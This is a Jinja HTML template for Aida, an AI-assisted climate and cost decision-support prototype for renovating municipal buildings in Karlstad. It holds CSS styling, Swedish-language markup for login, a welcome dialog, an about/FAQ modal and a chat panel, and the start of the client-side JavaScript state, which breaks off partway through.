.sheet-act { background: none; border: 0; padding: 2px 0; font: inherit; font-size: 12px; color: var(--kk-gray-500); cursor: pointer; }
.sheet-act:hover { color: var(--kk-dark-red); text-decoration: underline; }
.sheet-act:focus-visible { color: var(--kk-dark-red); outline: 2px solid var(--kk-dark-red); outline-offset: 2px; border-radius: 2px; }
.sheet-block-edited { color: var(--kk-gray-500); }
.sheet-block-suggestion { border: 1px dashed var(--kk-dark-red); border-radius: 6px; padding: 10px 14px; }
.sheet-block-suggestion > .sheet-block-who { color: var(--kk-dark-red); }
.sheet-edit-hint { font-size: 12px; color: var(--kk-gray-500); margin: 6px 0 0; }
.sheet-table-edit th, .sheet-table-edit td { padding: 3px 6px 3px 0; }
.sheet-cell-input { padding: 4px 6px; font-size: 14px; min-width: 8ch; }

/* === Editable cells (orchestration-redesign §12.4) ===
   A cell reads as text until you touch it. Drawing every editable value as an
   input box would turn a results table into a form, and most of the time the
   user is reading, not typing. The affordance appears on hover and focus, which
   is the spreadsheet convention. */
.cell-input { width: 100%; font: inherit; color: inherit; background: transparent; border: 1px solid transparent; border-radius: 4px; padding: 3px 6px; margin: -3px -6px; font-family: inherit; }
.cell-input:hover:not(:disabled) { border-color: var(--kk-gray-200); background: white; }
.cell-input:focus { outline: none; border-color: var(--kk-dark-red); background: white; box-shadow: 0 0 0 2px rgba(181,32,31,0.12); }
/* Stays on the non-text grey: a cell locked during a rerun has to look locked,
   and the only other cue is a cursor you have to hover to find. */
.cell-input:disabled { color: var(--kk-gray-400); cursor: not-allowed; }
.cell-input.saving { border-color: var(--kk-gold); background: var(--kk-cream); }
td.cell-num .cell-input { text-align: right; }
select.cell-input { cursor: pointer; }
.alt-qty-line { font-size: 12px; color: var(--kk-gray-500); margin-top: 2px; display: flex; align-items: center; gap: 4px; flex-wrap: wrap; }
.alt-qty .cell-input { width: 72px; margin: 0; text-align: right; color: var(--kk-charcoal); border-color: var(--kk-gray-200); background: white; }
.pick-toggle { display: inline-flex; align-items: center; gap: 4px; margin-top: 3px; margin-right: 8px; font-size: 12px; font-weight: 400; color: var(--kk-gray-500); cursor: pointer; }
.pick-share { font-size: 12px; font-weight: 400; color: var(--kk-gray-500); white-space: nowrap; }
.pick-qty { width: 56px; font: inherit; text-align: right; border: 1px solid var(--kk-gray-200); border-radius: 4px; padding: 1px 4px; }
.pick-qty:focus { outline: none; border-color: var(--kk-dark-red); }
a.palats-link { color: inherit; text-decoration: underline; }
.palats-login-note { color: var(--kk-gray-500); white-space: nowrap; }
.cell-remove { background: none; border: none; color: var(--kk-gray-500); cursor: pointer; font-size: 16px; line-height: 1; padding: 4px 6px; border-radius: 4px; font-family: inherit; }
.cell-remove:hover:not(:disabled) { color: var(--kk-dark-red); background: var(--kk-gray-100); }
.cell-remove:disabled { opacity: 0.3; cursor: not-allowed; }
.cell-add { padding: 10px 16px; border-top: 1px solid var(--kk-gray-200); }
.cell-add button { background: none; border: 1px dashed var(--kk-gray-300); color: var(--kk-gray-500); border-radius: 6px; padding: 6px 12px; font-size: 12px; cursor: pointer; font-family: inherit; }
.cell-add button:hover:not(:disabled) { border-color: var(--kk-dark-red); color: var(--kk-dark-red); }
.cell-add button:disabled { opacity: 0.4; cursor: not-allowed; }

/* === Confirm actions in chat (legacy, kept for history rendering) === */
.confirm-actions { display: none; }
.confirm-hint { display: none; }

/* === Sticky confirm bar above chat input === */
.confirm-bar { display: none; padding: 10px 16px; background: var(--kk-cream); border-top: 1px solid var(--kk-gray-200); align-items: center; gap: 10px; }
.confirm-bar.visible { display: flex; }
.confirm-bar .confirm-bar-text { flex: 1; font-size: 12px; color: var(--kk-gray-500); }
.confirm-bar .btn-confirm-sticky { padding: 8px 20px; background: var(--kk-dark-red); color: white; border: none; border-radius: 20px; font-size: 12px; font-weight: 600; cursor: pointer; font-family: inherit; transition: background 0.2s; }
.confirm-bar .btn-confirm-sticky:hover:not(:disabled) { background: var(--kk-burgundy); }
.confirm-bar .btn-confirm-sticky:disabled { opacity: 0.4; cursor: not-allowed; }

/* === Typing indicator (Feature 1) === */
.typing-indicator { display: flex; align-items: center; gap: 5px; padding: 10px 14px; }
.typing-dot { width: 7px; height: 7px; border-radius: 50%; background: var(--kk-gray-400); animation: typingBounce 1.2s ease-in-out infinite; }
.typing-dot:nth-child(2) { animation-delay: 0.2s; }
.typing-dot:nth-child(3) { animation-delay: 0.4s; }
@keyframes typingBounce { 0%, 60%, 100% { transform: translateY(0); opacity: 0.4; } 30% { transform: translateY(-6px); opacity: 1; } }
.elapsed-time { font-size: 12px; color: var(--kk-gray-500); margin-left: 4px; }
.typing-text { font-size: 12px; color: var(--kk-gray-500); margin-left: 8px; font-style: italic; }
.action-btn { padding: 6px 14px; background: var(--kk-dark-red); color: white; border: none; border-radius: 16px; font-size: 12px; font-weight: 600; cursor: pointer; font-family: inherit; transition: background 0.2s; }
.action-btn:hover:not(:disabled) { background: var(--kk-burgundy); }
.action-btn:disabled { opacity: 0.5; cursor: not-allowed; }
.project-rename-input { background: transparent; border: 1px solid var(--kk-gray-300); border-radius: 4px; padding: 2px 6px; font-size: inherit; font-family: inherit; color: inherit; outline: none; min-width: 120px; }
.project-rename-input:focus { border-color: var(--kk-charcoal); }
.meta-label { display: block; font-size: 14px; font-weight: 600; color: var(--kk-charcoal); margin-bottom: 5px; }
.meta-input { width: 100%; padding: 10px 12px; border: 1px solid var(--kk-gray-200); border-radius: 8px; font-size: 16px; font-family: inherit; color: var(--kk-charcoal); outline: none; }
.meta-input:focus { border-color: var(--kk-dark-red); box-shadow: 0 0 0 2px rgba(181,32,31,0.15); }
.meta-hint { font-size: 12px; color: var(--kk-gray-500); margin: 6px 0 18px; }
.meta-actions { display: flex; justify-content: flex-end; gap: 8px; }
.project-meta-line { font-size: 12px; color: var(--kk-gray-500); overflow: hidden; text-overflow: ellipsis; white-space: nowrap; }

/* === Reasoning expander (Feature 2) === */
.reasoning-toggle { background: none; border: none; color: var(--kk-gray-500); font-size: 12px; cursor: pointer; padding: 0; font-family: inherit; text-decoration: underline; white-space: nowrap; }
.reasoning-toggle:hover { color: var(--kk-charcoal); }
.reasoning-row td { padding: 4px 12px 8px 44px; font-size: 12px; color: var(--kk-gray-500); line-height: 1.5; background: var(--kk-gray-50); border-bottom: 1px solid var(--kk-gray-100); }

/* === Modal (Feature 5) === */
.modal-backdrop { position: fixed; inset: 0; background: rgba(0,0,0,0.4); z-index: 200; display: flex; align-items: center; justify-content: center; }
.modal-box { background: white; border-radius: 12px; padding: 32px; max-width: 560px; width: 90%; max-height: 80vh; overflow-y: auto; position: relative; }
.modal-box h2 { font-size: 18px; font-weight: 700; color: var(--kk-charcoal); margin-bottom: 16px; }
.modal-box p, .modal-box li { font-size: 16px; line-height: 1.6; color: var(--kk-charcoal); }
.modal-box ul { padding-left: 20px; margin: 8px 0; }
.modal-box section { margin-bottom: 20px; }
.modal-box h3 { font-size: 16px; font-weight: 600; color: var(--kk-charcoal); margin-bottom: 6px; }
/* metod.md rendered: its ## sections read like the dialog's own h3 sections. */
.about-method h2 { font-size: 16px; font-weight: 600; color: var(--kk-charcoal); margin: 20px 0 6px; }
.about-method h2:first-child { margin-top: 0; }
.about-method h3 { font-size: 16px; font-weight: 600; color: var(--kk-charcoal); margin: 12px 0 4px; }
.about-method p { margin: 0 0 8px; }
.about-method ul { padding-left: 18px; margin: 0 0 8px; }
.about-method table { border-collapse: collapse; width: 100%; font-size: 12px; margin: 6px 0 10px; }
.about-method th, .about-method td { text-align: left; vertical-align: top; padding: 4px 6px; border-bottom: 1px solid var(--kk-gray-200); }
.modal-close { position: absolute; top: 16px; right: 16px; background: none; border: none; cursor: pointer; color: var(--kk-gray-500); font-size: 20px; }
.modal-close:hover { color: var(--kk-charcoal); }

/* === Välkomstdialog ===
   Signaturen är likhetstecknet: ombyggnation väger ungefär lika tungt som
   nybyggnation. Approximationen sitter i glyfen, inte i påhittade staplar. */
#welcomeModal { background: rgba(68,68,68,0.45); padding: 20px; }
.welcome-box { background: white; border-radius: 12px; width: 100%; max-width: 620px; max-height: calc(100vh - 40px); overflow-y: auto; position: relative; box-shadow: 0 18px 48px rgba(68,68,68,0.22); }
.welcome-close { position: absolute; top: 14px; right: 14px; background: none; border: none; cursor: pointer; color: var(--kk-gray-500); font-size: 18px; line-height: 1; padding: 6px; border-radius: 50%; }
.welcome-close:hover { color: var(--kk-charcoal); background: rgba(0,0,0,0.04); }

.welcome-intro { padding: 34px 40px 26px; }
.welcome-eyebrow { font-size: 12px; font-weight: 700; letter-spacing: 1.6px; text-transform: uppercase; color: var(--kk-gray-500); margin-bottom: 14px; padding-right: 34px; }
.welcome-box h2 { font-size: 27px; font-weight: 700; letter-spacing: -0.5px; line-height: 1.15; color: var(--kk-charcoal); margin: 0 0 12px; }
.welcome-lead { font-size: 16.5px; font-weight: 300; line-height: 1.55; color: var(--kk-charcoal); margin: 0; }

/* Bakgrund och syfte: en lugn inramad mening, inte en figur att avkoda */
.welcome-why { margin: 4px 40px 0; padding: 15px 20px; background: var(--kk-cream); border-left: 3px solid var(--kk-gold); border-radius: 0 4px 4px 0; }
.welcome-why p { font-size: 16px; line-height: 1.65; color: var(--kk-text); margin: 0; }
.welcome-why strong { color: var(--kk-charcoal); font-weight: 700; }

.welcome-body { padding: 24px 40px 8px; }
.welcome-label { font-size: 12px; font-weight: 700; letter-spacing: 1.3px; text-transform: uppercase; color: var(--kk-gray-500); margin-bottom: 10px; }
.welcome-body p { font-size: 16px; line-height: 1.65; color: var(--kk-charcoal); margin: 0 0 24px; }

.welcome-tips { list-style: none; margin: 0 0 4px; padding: 0; }
.welcome-tips li { padding: 13px 0; border-top: 1px solid var(--kk-gray-100); }
.welcome-tips li:first-child { border-top: none; padding-top: 4px; }
.welcome-tips strong { display: block; font-size: 16px; font-weight: 700; color: var(--kk-charcoal); margin-bottom: 3px; }
.welcome-tips span { display: block; font-size: 16px; line-height: 1.6; color: var(--kk-gray-500); }

.welcome-note { padding: 4px 40px 0; font-size: 12px; line-height: 1.6; color: var(--kk-gray-500); }
.welcome-note a { color: var(--kk-dark-red); }
/* Sticky: kryssrutan och knappen ska nås utan att rulla, även på låga fönster. */
.welcome-foot { position: sticky; bottom: 0; background: white; border-top: 1px solid var(--kk-gray-100); display: flex; align-items: center; justify-content: space-between; gap: 20px; flex-wrap: wrap; padding: 16px 40px 18px; margin-top: 16px; }
.welcome-checkbox { display: flex; align-items: center; gap: 9px; font-size: 14px; color: var(--kk-gray-500); cursor: pointer; }
.welcome-checkbox input { width: 16px; height: 16px; accent-color: var(--kk-charcoal); cursor: pointer; margin: 0; }
.welcome-checkbox:hover { color: var(--kk-charcoal); }
.welcome-start { padding: 11px 26px; background: var(--kk-dark-red); color: white; border: none; border-radius: 5px; font-size: 16px; font-weight: 600; font-family: inherit; cursor: pointer; transition: background 0.2s; }
.welcome-start:hover { background: var(--kk-burgundy); }
.welcome-box :focus-visible { outline: 2px solid var(--kk-red-orange); outline-offset: 2px; }

@keyframes welcomeRise { from { opacity: 0; transform: translateY(16px) scale(0.985); } to { opacity: 1; transform: none; } }
.welcome-box { animation: welcomeRise 0.34s cubic-bezier(0.2, 0.8, 0.3, 1) both; }

@media (max-width: 560px) {
  #welcomeModal { padding: 0; align-items: stretch; }
  .welcome-box { max-width: none; border-radius: 0; max-height: 100vh; }
  .welcome-intro { padding: 30px 22px 22px; }
  .welcome-box h2 { font-size: 23px; }
  .welcome-lead { font-size: 16px; }
  .welcome-why { margin: 4px 22px 0; padding: 14px 16px; }
  .welcome-body { padding: 22px 22px 8px; }
  .welcome-note { padding: 4px 22px 0; }
  .welcome-foot { padding: 14px 22px 18px; gap: 12px; }
  .welcome-start { width: 100%; }
}
@media (prefers-reduced-motion: reduce) {
  .welcome-box { animation: none; }
}

/* === Step-back navigation (Feature 10) === */
.step-item.done { cursor: pointer; }
.step-item.done:hover { background: var(--kk-sand); }
.step-item:focus-visible { outline: 2px solid var(--kk-dark-red); outline-offset: 2px; }

/* === Responsive (Feature 9) === */
@media (max-width: 768px) {
  .main { flex-direction: column; overflow-y: auto; overflow-x: hidden; padding: 8px 12px 0; gap: 12px; }
  .chat-panel { width: 100%; min-height: 300px; max-height: 50vh; }
  .results-panel { width: 100%; }
  /* The pills keep their names here. Six of them do not fit, so the track
     scrolls sideways, which is why it owns the overflow rather than the bar:
     the mode switch has to stay put at the right while the steps slide. */
  .progress-bar { padding: 8px 12px; gap: 8px; }
  .step-item { padding: 4px 9px; }
  .topbar { padding: 0 12px; }
  /* No room for a fixed slot beside the buttons here: it pushed the user menu
     off a phone screen. Below the user icon, inside the bar, it takes no space. */
  .topbar-right { position: relative; }
  .save-indicator { position: absolute; right: 0; top: 100%; width: auto; font-size: 12px; line-height: 1; }
  .topbar-center { max-width: 120px; overflow: hidden; text-overflow: ellipsis; white-space: nowrap; }
  .summary { grid-template-columns: repeat(2, 1fr); }
  .card .value { font-size: 18px; }
  .comp-table { display: block; overflow-x: auto; -webkit-overflow-scrolling: touch; }
  body { height: auto; min-height: 100vh; }
  .results-content { max-height: none; }
  .footer { padding: 8px 12px; }
}
@media (max-width: 480px) {
  .summary { grid-template-columns: 1fr; }
  .saving-split dl { grid-template-columns: 1fr; }
  .chat-panel { max-height: 45vh; }
  .results-tabs { overflow-x: auto; }
  .tab { padding: 10px 12px; font-size: 12px; white-space: nowrap; }
  .topbar-center { display: none; }
  /* The even split between logo and right cluster exists to centre
     .topbar-center, which is hidden at this width. Left on, it hands the logo
     half the bar and squeezes "Pling på" and "Om verktyget" into three-line
     wraps. */
  .topbar-logo { flex: 0 0 auto; }
  .topbar-new-btn { padding: 0 9px; }
  .topbar-new-btn span { display: none; }
}
</style>
</head>
<body>

{% if has_supabase %}
<!-- Auth overlay -->
<div id="authOverlay">
  <div class="login-box">
    <h1>Aida</h1>
    <p>Klimatkalkyl och beslutsstöd för ombyggnationer</p>
    <input type="email" id="authEmail" placeholder="E-post" autofocus>
    <input type="password" id="authPassword" placeholder="Lösenord" onkeydown="if(event.key==='Enter')handleAuth()">
    <div id="authError" class="error" style="display:none"></div>
    <button onclick="handleAuth()" id="authSubmitBtn">Logga in</button>
    <div style="text-align:center;margin-top:12px;font-size:14px;color:var(--kk-gray-500)">
      <span id="authToggleText">Inget konto?</span>
      <a href="#" onclick="toggleAuthMode(event)" id="authToggleLink" style="color:var(--kk-dark-red)">Skapa konto</a>
    </div>
  </div>
</div>
<div id="appContainer">
{% endif %}

<!-- Top bar -->
<div class="topbar">
  <div class="topbar-logo">
    <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.5" stroke-linecap="round"><circle cx="12" cy="12" r="5"/><path d="M12 1v3M12 20v3M1 12h3M20 12h3M4.2 4.2l2.1 2.1M17.7 17.7l2.1 2.1M4.2 19.8l2.1-2.1M17.7 6.3l2.1-2.1"/></svg>
    <span>Aida</span>
  </div>
  {% if has_supabase %}
  <div class="topbar-center" id="projectDropdown" style="position:relative">
    <button class="project-btn" onclick="toggleProjectMenu()" id="projectBtn">
      <span id="projectName">Nytt projekt</span>
      <svg width="12" height="12" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><polyline points="6 9 12 15 18 9"/></svg>
    </button>
    <div class="dropdown-menu" id="projectMenu" style="display:none;left:50%;transform:translateX(-50%)">
      <div class="dropdown-header">Senaste projekt</div>
      <div id="projectList"></div>
      <div class="dropdown-divider"></div>
      <button class="dropdown-item" onclick="startRenameProject()">Byt namn på projektet</button>
      <button class="dropdown-item" onclick="openProjectMeta()">Fastighet och tidpunkt</button>
    </div>
  </div>
  <div class="topbar-right" id="userDropdown" style="position:relative;display:flex;align-items:center;gap:12px">
    <button class="topbar-new-btn" onclick="createNewProject()" title="Skapa nytt projekt" aria-label="Skapa nytt projekt"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5" stroke-linecap="round"><path d="M12 5v14M5 12h14"/></svg><span>Nytt projekt</span></button>
    <a href="#" class="btn-pill" id="soundToggle" onclick="toggleSound();return false" title="Pling när ett steg är klart, även om du är i en annan flik">🔔 Pling på</a>
    <a href="#" class="btn-pill" onclick="openAbout();return false">Om verktyget</a>
    <span id="saveIndicator" class="save-indicator" aria-live="polite"></span>
    <button class="user-btn" onclick="toggleUserMenu()">
      <svg width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.5"><path d="M20 21v-2a4 4 0 0 0-4-4H8a4 4 0 0 0-4 4v2"/><circle cx="12" cy="7" r="4"/></svg>
    </button>
    <div class="dropdown-menu dropdown-right" id="userMenu" style="display:none">
      <div class="dropdown-header" id="userEmail"></div>
      <div class="dropdown-divider"></div>
      <button class="dropdown-item" onclick="handleLogout()">Logga ut</button>
    </div>
  </div>
  {% else %}
  <div class="topbar-center"></div>
  <div class="topbar-right" style="display:flex;align-items:center;gap:12px"><button class="topbar-new-btn" onclick="createNewProject()" title="Skapa nytt projekt" aria-label="Skapa nytt projekt"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5" stroke-linecap="round"><path d="M12 5v14M5 12h14"/></svg><span>Nytt projekt</span></button><a href="#" class="btn-pill" id="soundToggle" onclick="toggleSound();return false" title="Pling när ett steg är klart, även om du är i en annan flik">🔔 Pling på</a><a href="#" class="btn-pill" onclick="openAbout();return false">Om verktyget</a><span id="saveIndicator" class="save-indicator" aria-live="polite"></span><span style="font-size:12px;color:var(--kk-gray-500)">Prototyp</span></div>
  {% endif %}
</div>

<!-- Progress tracker -->
<div class="progress-bar">
  <div class="progress-track">
    <button type="button" class="step-item" id="st-planering" disabled><span class="step-dot"></span>Projektbeskrivning</button>
    <span class="step-sep" aria-hidden="true">&#x203A;</span>
    <button type="button" class="step-item" id="st-baslinje" disabled><span class="step-dot"></span>Baslinje</button>
    <span class="step-sep" aria-hidden="true">&#x203A;</span>
    <button type="button" class="step-item" id="st-aterbruk" disabled><span class="step-dot"></span>&#xC5;terbruk</button>
    <span class="step-sep" aria-hidden="true">&#x203A;</span>
    <button type="button" class="step-item" id="st-nyproduktion" disabled><span class="step-dot"></span>Nyproduktion</button>
    <span class="step-sep" aria-hidden="true">&#x203A;</span>
    <button type="button" class="step-item" id="st-sammanstallning" disabled><span class="step-dot"></span>Sammanst&#xE4;llning</button>
    <span class="step-sep" aria-hidden="true">&#x203A;</span>
    <button type="button" class="step-item" id="st-uppfoljning" disabled><span class="step-dot"></span>Uppf&#xF6;ljning</button>
  </div>
  <div class="mode-switch" id="modeSwitch" role="group" aria-label="Vy">
    <button class="mode-btn active" id="mode-stepwise" onclick="setMode('stepwise')" title="Sex steg med bekr&#xE4;ftelse mellan varje">Stegvis</button>
    <button class="mode-btn" id="mode-document" onclick="setMode('document')" title="Allt i ett ark, ingen best&#xE4;md ordning">Chatt</button>
    <button class="mode-btn" id="mode-followup" onclick="setMode('followup')" title="Vad som faktiskt installerades, mot baslinje och plan">Uppf&#xF6;ljning</button>
  </div>
</div>

<!-- Main content -->
<div class="main">
  <!-- Chat panel -->
  <div class="chat-panel">
    <div class="chat-container">
      <div class="messages" id="messages">
        <div class="msg bot">Hej! Beskriv ditt projekt. Berätta vad byggnaden används till, byggnadsår, ungefärlig yta och vilka behoven är.</div>
      </div>
      <div class="confirm-bar" id="confirmBar">
        <span class="confirm-bar-text" id="confirmBarText"></span>
        <button class="btn-confirm-sticky" id="confirmBarBtn" onclick="confirmStep()"></button>
      </div>
      <div class="att-tray" id="attTray" aria-live="polite"></div>
      <div class="chat-input">
        {% if has_supabase %}<button id="attachBtn" class="attach-btn" type="button" onclick="document.getElementById('attachInput').click()" aria-label="Bifoga filer" title="Bifoga PDF, bild, Word eller Excel"><svg width="17" height="17" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M21.44 11.05l-9.19 9.19a6 6 0 0 1-8.49-8.49l9.19-9.19a4 4 0 0 1 5.66 5.66l-9.2 9.19a2 2 0 0 1-2.83-2.83l8.49-8.48"/></svg></button>
        <input id="attachInput" type="file" multiple hidden accept=".pdf,.png,.jpg,.jpeg,.webp,.gif,.docx,.xlsx,.csv,.txt" onchange="uploadAttachments(this.files); this.value=''">{% endif %}
        <textarea id="userInput" rows="1" placeholder="Skriv ditt meddelande..." aria-label="Meddelande" onkeydown="chatKeydown(event)" oninput="autoGrow(this)"></textarea>
        <button id="sendBtn" onclick="sendMessage()" aria-label="Skicka">
          <svg width="18" height="18" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><line x1="22" y1="2" x2="11" y2="13"/><polygon points="22 2 15 22 11 13 2 9 22 2"/></svg>
        </button>
      </div>
    </div>
    <div class="chat-disclaimer"></div>
  </div>

  <!-- Results panel -->
  <div class="results-panel" id="results">
    <div class="results-tabs" id="resultTabs" style="display:none">
      <button class="tab" id="tab-projekt" onclick="switchTab('projekt')" disabled>Projekt</button>
      <button class="tab" id="tab-baslinje" onclick="switchTab('baslinje')" disabled>Baslinje</button>
      <button class="tab" id="tab-alternativ" onclick="switchTab('alternativ')" disabled>Alternativ</button>
      <button class="tab" id="tab-rapport" onclick="switchTab('rapport')" disabled>Rapport</button>
    </div>
    <div class="results-content" id="resultContent">
      <div class="empty-state">
        <p>Beskriv ditt projekt i chatten för att börja.</p>
      </div>
    </div>
  </div>
</div>

<!-- Footer -->
<div class="footer" style="display:flex;justify-content:center;align-items:center;gap:8px">
  <span style="font-size:12px;color:var(--kk-gray-500)">Aida kan g&#xF6;ra misstag. Kontrollera viktig information.</span>
</div>

<!-- Välkomstdialog: visas första besöket, går att kalla tillbaka från Om Aida -->
<div id="welcomeModal" class="modal-backdrop" style="display:none" onclick="if(event.target===this)closeWelcome()" role="dialog" aria-modal="true" aria-labelledby="welcomeTitle">
  <div class="welcome-box">
    <button class="welcome-close" onclick="closeWelcome()" aria-label="Stäng">&#x2715;</button>

    <div class="welcome-intro">
      <div class="welcome-eyebrow">Karlstads kommun &middot; Klimatneutrala Karlstad 2030</div>
      <h2 id="welcomeTitle">Välkommen till Aida</h2>
      <p class="welcome-lead">Ett beslutsstöd som räknar fram klimatpåverkan och kostnad för ett ombyggnadsprojekt medan valen fortfarande går att ändra.</p>
    </div>

    <div class="welcome-why">
      <p>Ombyggnationer och renoveringar orsakar <strong>ungefär lika stora utsläpp som nybyggnationer</strong>, men det är nybyggnationerna som räknas på. Aida finns för att göra beräkningen snabb nog att hinnas med även i ett vanligt ombyggnadsprojekt.</p>
    </div>

    <div class="welcome-body">
      <div class="welcome-label">Vad Aida gör</div>
      <p>Du beskriver projektet med egna ord i chatten. Aida tar fram en klimatbaslinje, letar återbruk, jämför klimatoptimerade nyinköp och rankar alternativen på både utsläpp och kronor. Resultatet blir ett underlag du kan ta med dig i genomförandet av projektet.</p>

      <div class="welcome-label">Så får du bäst resultat</div>
      <ul class="welcome-tips">
        <li>
          <strong>Dela upp stora projekt</strong>
          <span>Kör en analys per byggnadsdel eller etapp. En hel fastighet i en enda beskrivning ger grövre siffror än tre avgränsade analyser.</span>
        </li>
        <li>
          <strong>Beskriv behoven framåt</strong>
          <span>Ju tydligare du berättar vad lokalen ska användas till och vad som ska åtgärdas, desto mer precist blir resultatet. Befintliga material och skick hjälper också. Du behöver inte vara noggrann, Aida visar vilka antaganden den gjort.</span>
        </li>
        <li>
          <strong>Rätta Aida i chatten</strong>
          <span>Stämmer inte ett antagande, skriv det. Du kan justera mitt i flödet och be om en ny beräkning.</span>
        </li>
      </ul>
    </div>

    <div class="welcome-note">Aida är en prototyp. Resultaten är ett underlag för beslut, inte ett klimatbokslut. Metod, datakällor och begränsningar finns under <a href="#" onclick="closeWelcome();openAbout();return false">Om verktyget</a>.</div>

    <div class="welcome-foot">
      <label class="welcome-checkbox" for="welcomeDontShow">
        <input type="checkbox" id="welcomeDontShow">
        <span>Visa inte det här igen</span>
      </label>
      <button class="welcome-start" id="welcomeStartBtn" onclick="closeWelcome()">Kom igång</button>
    </div>
  </div>
</div>

<!-- About modal (Feature 5) -->
<div id="projectMetaModal" class="modal-backdrop" style="display:none" onclick="if(event.target===this)closeProjectMeta()" role="dialog" aria-modal="true" aria-labelledby="projectMetaTitle">
  <div class="modal-box" style="max-width:440px">
    <button class="modal-close" onclick="closeProjectMeta()" aria-label="St&#xE4;ng">&#x2715;</button>
    <h2 id="projectMetaTitle">Fastighet och tidpunkt</h2>
    <p style="margin-bottom:22px">Kopplar analysen till en byggnad och en ungef&#xE4;rlig tidpunkt, s&#xE5; att flera analyser p&#xE5; samma fastighet g&#xE5;r att l&#xE4;sa ihop och planera efter. B&#xE5;da f&#xE4;lten &#xE4;r frivilliga.</p>
    <label class="meta-label" for="metaPropertyRef">Fastighet eller objektsnummer</label>
    <input class="meta-input" id="metaPropertyRef" type="text" maxlength="120" placeholder="T.ex. Stadsbiblioteket">
    <p class="meta-hint">Samma ben&#xE4;mning som i Pythagoras, om du har den.</p>
    <label class="meta-label" for="metaPlannedStart">Planerad utf&#xF6;randetidpunkt</label>
    <input class="meta-input" id="metaPlannedStart" type="month">
    <p class="meta-hint">Ungef&#xE4;rlig m&#xE5;nad r&#xE4;cker. L&#xE4;mna tomt om det inte &#xE4;r best&#xE4;mt &#xE4;n.</p>
    <div class="meta-actions">
      <button class="btn btn-secondary" onclick="closeProjectMeta()">Avbryt</button>
      <button class="btn" onclick="saveProjectMeta()">Spara</button>
    </div>
  </div>
</div>

<div id="aboutModal" class="modal-backdrop" style="display:none" onclick="if(event.target===this)closeAbout()">
  <div class="modal-box">
    <button class="modal-close" onclick="closeAbout()" aria-label="St&#xE4;ng">&#x2715;</button>
    <h2>Om Aida</h2>
    <section>
      <h3>Vad &#xE4;r Aida?</h3>
      <p>Aida &#xE4;r ett AI-drivet beslutsst&#xF6;d f&#xF6;r klimatber&#xE4;kning vid ombyggnation av kommunala fastigheter. Verktyget utvecklas inom Klimatneutrala Karlstad 2030, finansierat av Vinnova, Energimyndigheten och Formas inom ramen f&#xF6;r strategiska innovationsprogrammet Viable Cities.</p>
    </section>
    <!-- Method, sources and limits come from data/knowledge/metod.md, the same
         file Aida's advisory answers cite, so the two cannot drift apart. -->
    <section class="about-method" id="aboutMethod"></section>
    <script type="application/json" id="aboutMethodSource">{{ method_md|tojson }}</script>
    <!-- Questions testers actually asked (feedback/johanna-2026-04.md,
         johanna-2026-06.md), answered where they look for help. HENRIC-2145. -->
    <section id="aboutFaq">
      <h3>Vanliga frågor</h3>
      <p><strong>Hur lång tid tar en analys?</strong><br>
      Varje steg brukar ta någon eller några minuter. Stora projekt räknas i delar samtidigt, så ett projekt med ett trettiotal byggdelar får sin baslinje på ungefär två minuter. Du kan byta flik medan Aida räknar. Med Pling i sidhuvudet hörs det när ett steg är klart.</p>
      <p><strong>Vilka byggdelar klarar Aida?</strong><br>
      Golv, innerväggar, innertak, kakel och klinker, målning, dörrar, fönster, isolering, fasad, ventilation, VVS, el, belysning, radiatorer, sanitet, vitvaror, storköksutrustning, fast inredning, hiss, stomme (reglar, virke, limträ och stål) och lösa möbler. Möbler jämförs bara inom samma sort, stolar med stolar och bord med bord, och räknas i styck. Hittar Aida inget passande material i databaserna gör den en egen uppskattning och märker den som uppskattning.</p>
      <p><strong>Hur byter jag namn på ett projekt?</strong><br>
      Klicka på projektnamnet mitt i sidhuvudet och välj Byt namn på projektet. Där byter du också mellan dina projekt. På en smal mobilskärm syns inte projektmenyn än, där behöver du en dator eller surfplatta.</p>
      <p><strong>Hur stor är AI:ns egen klimatpåverkan?</strong><br>
      En hel analys ger i storleksordningen 0,02 till 0,4 kg CO<sub>2</sub>e, troligast runt 0,1 kg. Det är ungefär som att koka en kanna vatten, och omkring en tiotusendel av ett enda golv i ett lärarrum.</p>
    </section>
    <section>
      <h3>Kontakt</h3>
      <p>Henric Barkman, <a href="mailto:henric.barkman@karlstad.se" style="color:var(--kk-red)">henric.barkman@karlstad.se</a></p>
    </section>
    <section style="margin-bottom:0">
      <p><a href="#" onclick="closeAbout();openWelcome(true);return false" style="color:var(--kk-dark-red)">Visa introduktionen igen</a></p>
    </section>
  </div>
</div>

{% if has_supabase %}</div><!-- /appContainer -->{% endif %}

<script>
// Configure marked
if (typeof marked !== 'undefined') {
  marked.setOptions({ breaks: true, gfm: true });
}

// Errors shown in the chat, counted where every error path ends up (addMsg and
// addReply), so sendMessage can tell whether the call its message started
// failed without each handler having to report back.
let _sendFailures = 0;
let _lastSentText = null;
// Material-type groups the user has folded out, "<component id>\u0001<label>",
// so a redraw (a choice undone, a rerun) does not fold them back.
const _openAltGroups = new Set();

let _step = 'idle';
let state = {
  project: null, baseline: null, alternatives: null,
  selections: {}, pendingIntake: null, reportMarkdown: null,
  // Orchestration increment 4: the full chat, displayed and remembered. Durable
  // per analysis (analyses.conversation_data). Entries tagged with a `role` are
  // the model's context; see llmHistory().
  conversation: [],
  // Orchestration increment 2: standing user directives that shape alternatives.
  // global = applies to every component ("bara svenska tillverkare"); byComponent
  // = scoped to one component ("tänk bredare på golv"). Persisted per analysis and
  // REPLAYED into every alternatives rerun so refinements stop vanishing.
  directives: {global: [], byComponent: {}},
  // Orchestration increment 3: which alternative the user chose per component,
  // kept apart from the concrete binding in `selections`. Durable across reruns
  // so a choice is only lost when the alternative genuinely stops being offered.
  selectionIntent: {},
  // Which building the analysis is about, and roughly when the work is planned.
  // Both optional, both free of the analysis flow: nothing downstream reads them
  // yet. They are stored so a year of test runs adds up to a usable set instead
  // of a pile of unrelated reports. propertyRef is free text (a Pythagoras
  // designation if the user has one), plannedStart is 'YYYY-MM' in the UI and
  // 'YYYY-MM-01' in the database.
  propertyRef: '',
  plannedStart: '',
